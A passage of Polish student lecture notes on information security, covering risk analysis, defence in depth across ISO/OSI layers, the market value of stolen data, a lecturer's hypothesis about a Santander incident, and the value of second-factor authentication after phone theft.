- Silne hasła
- Autoryzacja wieloskładnikowa (2FA)
- Walidacja wejścia (input validation)

**Zaleta**: Jeśli atakujący przełamie jedną warstwę, nadal ma przed sobą kilka innych.

## Analiza ryzyka i podatności

**[Wstaw tutaj slajd: 0__3_.pdf - strona 32]**

Wykładowca przedstawił diagram pokazujący związki między różnymi elementami zarządzania ryzykiem.

### Kluczowe pojęcia

**AKTYW** (w centrum diagramu):
- To, co ma wartość dla organizacji
- W kontekście bezpieczeństwa IT: **informacja** i **dane**
- Aktywa mogą mieć wartość dla firmy, ale też wartość na czarnym rynku

**PODATNOŚĆ**:
- Słabość w systemie, która może być wykorzystana
- Podatności zawsze istnieją
- Niemożliwe jest stworzenie systemu całkowicie bez podatności

**ZAGROŻENIE**:
- Potencjalne niebezpieczeństwo
- Ktoś lub coś, co może wykorzystać podatność

**RYZYKO**:
- Kombinacja:
  - Prawdopodobieństwa wystąpienia zagrożenia
  - Potencjalnych szkód
- Ryzyko = Podatność × Zagrożenie × Wartość Aktywu

**WYMAGANIA ZABEZPIECZEŃ**:
- Co musimy zrobić, żeby chronić aktywa
- Wynikają z analizy ryzyka

**DZIAŁANIE** (zabezpieczenia):
- Konkretne środki ochrony
- Techniczne (firewalle, szyfrowanie)
- Organizacyjne (procedury, szkolenia)
- Fizyczne (ochrona, kamery)

### Związki między elementami

1. **AKTYW wykorzystuje → PODATNOŚĆ**
   - Każdy aktyw ma jakieś podatności

2. **AKTYW zabezpiecza → DZIAŁANIE**
   - Wprowadzamy zabezpieczenia, żeby chronić aktywa

3. **AKTYW zwiększa → PODATNOŚĆ**
   - Więcej aktywów = więcej potencjalnych punktów ataku

4. **PODATNOŚĆ zagraża → INFORMACJA**
   - Przez podatność można dostać się do informacji

5. **PODATNOŚĆ zwiększa → RYZYKO**
   - Więcej podatności = większe ryzyko

6. **DZIAŁANIE redukuje → RYZYKO**
   - Zabezpieczenia zmniejszają ryzyko

7. **WYMAGANIA ZABEZPIECZEŃ określa → RYZYKO**
   - Na podstawie analizy ryzyka określamy, jakie zabezpieczenia są potrzebne

8. **DZIAŁANIE wymusza → WYMAGANIA ZABEZPIECZEŃ**
   - Konkretne działania muszą spełniać określone wymagania

9. **WARTOŚĆ posiada → INFORMACJA**
   - Informacja ma wartość (dla firmy i na rynku)

### Kluczowa uwaga o wartości

Wykładowca podkreślił bardzo ważny punkt:

> "Jeżeli skupi się ten zespół tylko na wartości dla firmy, to może pominąć kwestię tego, że ta wartość **na rynku** jest znacznie wyższa niż dla tej firmy."

Co to oznacza? Przykład:

Firma X ma bazę danych z adresami email 100,000 klientów. Dla firmy X ta baza jest warta np. 10,000 zł (mogą wysyłać newslettery, promocje).

Ale na czarnym rynku ta sama baza może być warta 100,000 zł, ponieważ:
- Spamerzy zapłacą za dostęp
- Oszuści użyją do phishingu
- Konkurencja chce znać klientów firmy X

Jeśli zespół bezpieczeństwa ocenia tylko wartość dla firmy (10,000 zł), może uznać, że nie warto inwestować w drogie zabezpieczenia. Ale skoro wartość na rynku wynosi 100,000 zł, atakujący będą bardzo zmotywowani, żeby te dane ukraść.

### Decyzja o zabezpieczeniach

Kluczowe pytanie: **Czy opłaca się wykorzystać podatność?**

Jeśli:
- Koszt ataku (przełamania zabezpieczeń) > Wartość danych

To atakujący wybierze łatwiejszy cel.

Ale jeśli:
- Koszt ataku < Wartość danych

To firma jest atrakcyjnym celem.

**Wyjątek**: Atak celowy (targeted attack). Jeśli atakujący ma konkretny powód, żeby zaatakować akurat tę firmę (np. zemsta, szpiegostwo państwowe), to wartość nie ma znaczenia. Zaatakują bez względu na koszt.

### Przykład z Santanderem

Wykładowca wspomniał o incydencie z Santander Bankiem w maju 2024 roku. Był to atak na klientów banku, gdzie:
- Klienci stracili około 2 miliony złotych
- Bank szybko zrekompensował straty

Wykładowca zasugerował, że mogło to być coś więcej niż zwykły atak na klientów.

**Kontekst**:
- Bank austriacki Erste chciał kupić akcje Santandera
- Wartość transakcji: około 7 miliardów euro
- Kilka dni przed incydentem Komisja Europejska wydała pozytywną opinię o przejęciu

**Hipoteza**:
- Ktoś mógł celowo zaatakować Santandera, żeby:
  - Obniżyć cenę akcji
  - Kupić akcje taniej
  - Poczekać, aż cena wróci do normy
  - Sprzedać z zyskiem
- Nawet 1% z 7 miliardów euro to 70 milionów euro

**Efekt**:
- Klienci stracili 2 miliony zł (zostało szybko zwrócone)
- Ale manipulant giełdowy mógł zarobić dziesiątki milionów euro
- "Atak atakowi nierówny" - pozornie to był prosty atak na klientów, ale faktycznym celem mogła być manipulacja giełdowa

### Znikające informacje

Wykładowca zauważył, że informacje o incydencie z Santanderem bardzo szybko zniknęły z internetu. "PR zadbał o to" - dział public relations banku skutecznie wyciszył sprawę.

To pokazuje, jak ważna jest dla wielkich instytucji kontrola nad informacją. Negatywna informacja może:
- Obniżyć cenę akcji
- Utracić zaufanie klientów
- Przynieść straty większe niż sam incydent

## Rozszerzanie usług z zakresu bezpieczeństwa

**[Wstaw tutaj slajd: 0__3_.pdf - strona 33]**

Wykładowca przedstawił tabelę pokazującą, jak rozszerzać zabezpieczenia w zależności od poziomu bezpieczeństwa systemu.

### Tabela usług bezpieczeństwa (w skrócie)

**Poziomy bezpieczeństwa (warstwy)**:
- Warstwa 1, 2, 3, 4, 5, 6, 7 (odpowiadające warstwom modelu ISO/OSI)

**Usługi**:

1. **Uwierzytelnianie tożsamości hosta**: Potwierdza, że łączysz się z właściwym serwerem
   - Dostępne w warstwach: 3, 4, 7

2. **Uwierzytelnianie pochodzenia danych**: Potwierdza, skąd pochodzą dane
   - Dostępne w warstwach: 3, 4, 7

3. **Usługi kontroli dostępu**: Kto ma dostęp do jakich zasobów
   - Dostępne w warstwach: 3, 4, 7

4. **Poufność trybu połączeniowego**: Szyfrowanie danych w trakcie transmisji
   - Dostępne w warstwach: 1, 2, 3, 4, 6, 7

5. **Poufność trybu bezpołączeniowego**: Szyfrowanie pojedynczych pakietów
   - Dostępne w warstwach: 2, 3, 4, 6, 7

6. **Poufność określonego obszaru systemu**: Szyfrowanie tylko wybranych części
   - Dostępne w warstwach: 6, 7

7. **Poufność przepływu danych**: Ukrywanie metadanych (kto z kim się komunikuje)
   - Dostępne w warstwach: 1, 3, 7

8. **Integralność trybu połączeniowego z odzyskiwaniem**: Wykrywanie modyfikacji i naprawa
   - Dostępne w warstwach: 4, 7

9. **Integralność trybu połączeniowego bez odzyskiwania**: Wykrywanie modyfikacji bez naprawy
   - Dostępne w warstwach: 3, 4, 7

10. **Integralność trybu bezpołączeniowego**: Sprawdzanie integralności pojedynczych pakietów
    - Dostępne w warstwach: 3, 4, 7

11. **Integralność trybu połączeniowego określonego obszaru systemu**: Sprawdzanie integralności wybranych części
    - Dostępne w warstwach: 7

12. **Integralność trybu bezpołączeniowego określonego obszaru systemu**: j.w. dla trybu bezpołączeniowego
    - Dostępne w warstwach: 7

13. **Niezaprzeczalność pochodzenia**: Dowód, kto wysłał wiadomość (nie może temu zaprzeczyć)
    - Dostępne w warstwach: 7

14. **Niezaprzeczalność doręczenia**: Dowód, że wiadomość dotarła (odbiorca nie może temu zaprzeczyć)
    - Dostępne w warstwach: 7

### Kluczowa idea

Im więcej warstw zabezpieczymy, tym trudniej zaatakować system. Jeśli zabezpieczymy tylko warstwę 7 (aplikację), atakujący może zaatakować warstwę 3 (sieć) i ominąć zabezpieczenia aplikacji.

Jeśli zabezpieczymy warstwy 3, 4, 6, i 7, atakujący musi przełamać wszystkie te warstwy, co jest znacznie trudniejsze.

## Zakończenie wykładu - tożsamość cyfrowa

Wykładowca zakończył wykład pytaniem do studentów:

> "Wyobraźcie sobie państwo, że macie na smartfonie pełną tożsamość cyfrową i wasz smartfon został skradziony. Jak wygląda procedura? Co się wtedy robi?"

### Odpowiedzi studentów

**Student 1 (użytkownik iPhone)**:
- Przez "Find My" oznaczam jako skradziony
- Jest wtedy zablokowany permanentnie przez Apple'a

**Student 2 (użytkownik Androida)**:
- Chyba przez konto Google można oznaczyć
- Łączą się wszystkie konta w jedno główne androidowe konto
- Można oznaczyć w Google, że urządzenie zostało skradzione

### Pytania prowokacyjne wykładowcy

**Przez co oznaczacie?**
- Przez przeglądarkę

**Na czym?**
- Na komputerze

**A wie pan, jak się zalogować przez komputer?**
- Jeszcze można przez osobę trzecią oznaczyć (ale musi się podać hasło)

### Kluczowa obserwacja

Wykładowca zwrócił uwagę: **A nie prościej by było mieć drugi czynnik, który autoryzuje?**

Co to oznacza?
- Jeśli mamy smartfon jako jedyny sposób uwierzytelniania, to jego kradzież = utrata dostępu do wszystkiego
- Jeśli mamy dodatkowo smartwatch, drugi telefon, token sprzętowy, to:
  - Możemy zablokować skradziony telefon
  - Nadal mamy dostęp do naszych kont
  - Dwa urządzenia zgubić jednocześnie to znacznie trudniej

### Problem z inteligentnymiymi zegarkami

Wykładowca wspomniał o swoim doświadczeniu:
- Niektóre smartwatche nie pozwalają na ustawienie godziny bez aplikacji na telefonie
- To oznacza, że zegarek jest bezużyteczny bez telefonu
- Ale niektóre zegarki mają eSIM (wbudowaną kartę SIM)
  - Można dzwonić z zegarka
  - Można odbierać wiadomości
  - Można blokować telefon przez zegarek

**Koszt**: Około 9 zł miesięcznie za dodatkową linię eSIM w zegarku

**Perspektywa studenta**: "To dwa piwa miesięcznie"

**Perspektywa wykładowcy**: "Jak pan policzy, ile będą kosztowały tabletki na uspokojenie [po kradzieży telefonu], to może pan dojść do wniosku, że 9 zł miesięcznie to dobra inwestycja."

### Podsumowanie

Wykładowca chciał uświadomić studentom, że:
- Pełna tożsamość cyfrowa na jednym urządzeniu to ryzyko
- Warto mieć backup (drugi czynnik uwierzytelniania)
- Koszt zabezpieczenia (9 zł/miesiąc) jest nieporównywalnie mniejszy niż koszt utraty dostępu do wszystkiego

To było zakończenie wykładu, które w sprytny sposób połączyło całość tematu:
- Big Data i śledzenie
- Socjotechnikę
- Czynnik ludzki
- Zabezpieczenia wielopoziomowe
- Praktyczne zastosowanie w codziennym życiu

## Podsumowanie najważniejszych tematów

Wykład obejmował bardzo szeroki zakres tematów związanych z bezpieczeństwem danych i systemów informatycznych:

1. **Big Data i wykorzystanie danych**: Dane są zbierane na masową skalę i wykorzystywane do optymalizacji produktów, targetowania reklam, analizy rynku, a nawet wywiadu gospodarczego.

2. **Monetyzacja danych osobowych**: Nasze dane mają ogromną wartość rynkową, często większą niż sobie uświadamiamy. Firmy zarabiają na sprzedaży naszych danych, podczas gdy my otrzymujemy tylko symboliczne zniżki.

3. **Real-Time Bidding**: Każdy z nas jest towarem, który jest sprzedawany w aukcjach reklamowych trwających 200 milisekund. Reklamodawcy licytują, ile zapłacą za wyświetlenie nam reklamy.

4. **Ciasteczka i śledzenie**: Cookies, trackery, piksele szpiegujące - wszystko to służy do monitorowania naszej aktywności online. Nawet strony rządowe używają tych technologii.

5. **Socjotechnika**: Siedem fundamentalnych reguł psychologicznych (wzajemności, konsekwencji, dowodu społecznego, sympatii, autorytetu, niedostępności, wartości) jest wykorzystywanych do manipulacji ludźmi.

6. **Komunikacja niewerbalna**: Systemy AI potrafią już interpretować naszą mimikę, ton głosu, język ciała. Mogą przewidywać nasze emocje i zachowania.

7. **Czynnik ludzki**: Ludzie są najsłabszym ogniwem w systemie bezpieczeństwa. Błędy, nieuwaga, brak wiedzy, a także celowe działania pracowników mogą prowadzić do incydentów.

8. **Podatności systemowe**: Każdy system ma podatności. Kluczem jest minimalizacja ryzyka przez zabezpieczenia wielopoziomowe.

9. **Obrona wielopoziomowa**: Zabezpieczenia powinny być wdrożone na wszystkich warstwach modelu ISO/OSI, nie tylko na warstwie aplikacji.

10. **Analiza ryzyka**: Wartość aktywów na czarnym rynku może być znacznie wyższa niż wartość dla firmy. To musi być uwzględnione przy ocenie ryzyka.

Wykład był praktycznym wprowadzeniem do świata cyberbezpieczeństwa, pokazującym realne zagrożenia i realn przypadki naruszeń bezpieczeństwa w Polsce. Wykładowca skutecznie połączył teorię z praktyką, używając przykładów z prawdziwego życia (Idea Bank, BZ WBK, mBank, KNF, Santander) oraz własnych doświadczeń z analizy systemów.

Najważniejsze przesłanie: w cyfrowym świecie nie jesteśmy biernymi obserwatorami, ale aktywnymi uczestnikami, często nieświadomymi, gry o ogromne pieniądze. Nasze dane, nasza uwaga, nasze zachowania - wszystko to ma wartość i jest wykorzystywane przez różne podmioty. Świadomość tych mechanizmów to pierwszy krok do ochrony siebie i swoich danych.